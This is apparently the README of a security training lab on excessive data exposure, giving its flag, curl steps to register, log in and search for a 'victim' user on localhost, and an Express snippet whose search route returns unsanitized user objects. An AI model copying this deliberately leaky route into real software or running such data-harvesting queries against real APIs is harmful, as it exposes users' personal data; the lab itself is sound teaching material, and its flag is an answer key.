# Excessive Data Exposure — Hard

**Category:** 07-api
**Flag:** `FLAG{excessive_data_exposure_hard_ok}`

## Objective

Both id-based endpoints now go through a shared sanitizer — genuinely
fixed, consistently applied. There's also a user search feature.

## Run

```bash
./run.sh   # port 15003
```

## Curl

```bash
curl -s -X POST http://localhost:15003/register -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}'
TOKEN=$(curl -s -X POST http://localhost:15003/login -H 'Content-Type: application/json' -d '{"username":"attacker"}' | python3 -c "import sys,json;print(json.load(sys.stdin)['token'])")

curl -s "http://localhost:15003/api/users/search?q=victim" -H "Authorization: Bearer $TOKEN"
```

## The Bug

```js
function sanitizeUser(user) { return { id: user.id, username: user.username, email: user.email }; }
// ...
app.get('/api/users/search', auth, (req, res) => {
  res.json({ results: matches });   // 🚨 raw objects — never calls sanitizeUser()
});
```

A genuinely good fix (a single, reusable allowlist helper) only
protects the call sites that actually use it. Whoever wrote the search
feature either didn't know `sanitizeUser()` existed or didn't think to
reach for it — the helper being correct doesn't help if it isn't
applied everywhere data leaves the API.
